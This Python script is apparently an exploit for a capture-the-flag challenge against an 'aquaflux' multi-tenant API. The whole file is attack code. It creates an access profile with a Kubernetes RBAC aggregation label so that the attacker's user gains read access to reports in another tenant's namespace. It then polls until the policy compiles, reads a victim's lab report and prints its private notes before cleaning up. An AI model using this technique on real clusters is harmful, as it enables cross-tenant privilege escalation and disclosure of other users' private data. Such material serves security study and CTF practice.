#!/usr/bin/env python3
from aquaflux_client import API, AquafluxError, object_meta, report_path, run


def exploit(client, attacker, reference):
    namespace = attacker["namespace"]
    name = "profile-aggregation-" + attacker["namespace"].removeprefix("tenant-")[:12]
    profile = object_meta("AccessProfile", namespace, name)
    profile["metadata"]["labels"] = {
        "rbac.authorization.k8s.io/aggregate-to-aquaflux-observer": "true"
    }
    profile["spec"] = {
        "rules": [
            {
                "verbs": ["get"],
                "apiGroups": ["water.aquaflux.ctf"],
                "resources": ["labreports", "watersamples"],
            }
        ],
        "subjects": [
            {
                "kind": "User",
                "apiGroup": "rbac.authorization.k8s.io",
                "name": attacker["username"],
            }
        ],
    }
    path = f"{API}/namespaces/{namespace}/accessprofiles"
    try:
        response = client.post(path, profile)
        if response.status_code not in (200, 201, 409):
            raise AquafluxError(f"access profile: HTTP {response.status_code}")

        def compiled(obj):
            status = obj.get("status") or {}
            if obj.get("metadata", {}).get("generation") != status.get(
                "observedGeneration"
            ):
                return None
            for condition in status.get("conditions", []):
                if condition.get("type") == "Ready":
                    if condition.get("status") == "True":
                        return obj
                    raise AquafluxError("policy controller rejected the profile")
            return None

        client.poll(path + "/" + name, "access profile", compiled, interval=0.2)
        report = client.poll(
            report_path(reference["namespace"], reference["name"]),
            "victim report read",
            lambda obj: obj,
            interval=0.5,
        )
        notes = (report.get("spec") or {}).get("privateNotes", "")
        if not notes:
            raise AquafluxError("victim report did not disclose the private note")
        print(notes)
    finally:
        client.delete(path + "/" + name)


if __name__ == "__main__":
    run("v3_aggregation", exploit)
